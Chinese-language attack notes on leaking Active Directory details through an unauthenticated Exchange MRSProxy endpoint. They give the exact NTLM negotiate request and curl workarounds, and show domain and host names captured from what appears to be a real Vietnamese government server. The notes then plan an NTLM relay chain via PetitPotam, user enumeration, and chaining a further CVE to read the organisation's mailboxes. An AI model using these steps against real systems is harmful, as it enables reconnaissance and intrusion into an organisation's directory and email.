# Exchange MRSProxy 未认证 NTLM 泄露（附 CVE-2026-62911 前置）

## 端点

```
GET /Microsoft.Exchange.MailboxReplicationService.ProxyService
→ HTTP/1.1 401 Scoped
  WWW-Authenticate: Negotiate
```

HTTP.sys 托管、**不走 IIS**，没有 Extended Protection（EPA）→ 可做 NTLM relay 目标。
同一台 Exchange 的 `/EWS/MRSProxy.svc` 走 IIS，有 EPA，不是 relay 目标。

## 三步拿 AD 信息（无凭据）

1. 空请求 → `401` + `WWW-Authenticate: Negotiate`（无 token，说明接受匿名 Negotiate 协商）。
2. 带 NTLMSSP NEGOTIATE（type 1）：

```
Authorization: Negotiate TlRMTVNTUAABAAAAB4IIogAAAAAAAAAAAAAAAAAAAAAGAbEdAAAADw==
```

3. 服务端回 `401` + `WWW-Authenticate: Negotiate <base64 type-2>`，解析 TargetInfo AV 对。

实测返回（越南 GSO）：

```
NbDomainName   = NSO
NbComputerName = TCTK-EX-2019-02
DnsDomainName  = NSO.GOV.VN
DnsComputerName= TCTK-EX-2019-02.nso.gov.vn
DnsTreeName    = NSO.GOV.VN
Timestamp      = 2026-11-23T02:22Z
```

脚本：`scripts/ntlm-info-leak.py`（直接输出 JSON）。

**注意 HTTP 版本**：curl 默认协商 HTTP/2 时 type1 可能被拒（400）；加 `--http1.1` 稳定。
自己构造的 type1 如果 flags 不对也会 400，用上面那串标准 base64。

## 前置核对（决定值不值得推）

1. `X-OWA-Version` 比对修复线：2019 CU15 `< 15.2.1748.48` 受影响；CU14 `< 15.2.1544.43`。
2. 端点是否存在（上面的 401 Negotiate）。
3. **能不能造出一次机器账号回连**：PetitPotam 需要目标 SMB(445)/EFSRPC(135) 对可达，
   且 relay 目标不能是触发机自己（PoC 明确「两台 Exchange」）。
   → 外网只有 443、全段只有一台 Exchange 时，这条链**到 NTLM 泄露为止**，别写成 RCE。

## 拿到域之后还能干什么

- 用户枚举口径统一（`user@NSO.GOV.VN`）；
- 对 OWA / VPN / ADCS 做靶向核对；
- 如果后续从别的面拿到任意 AD 账号，CVE-2026-96940（任意已认证用户读全组织邮箱）可直接接上。
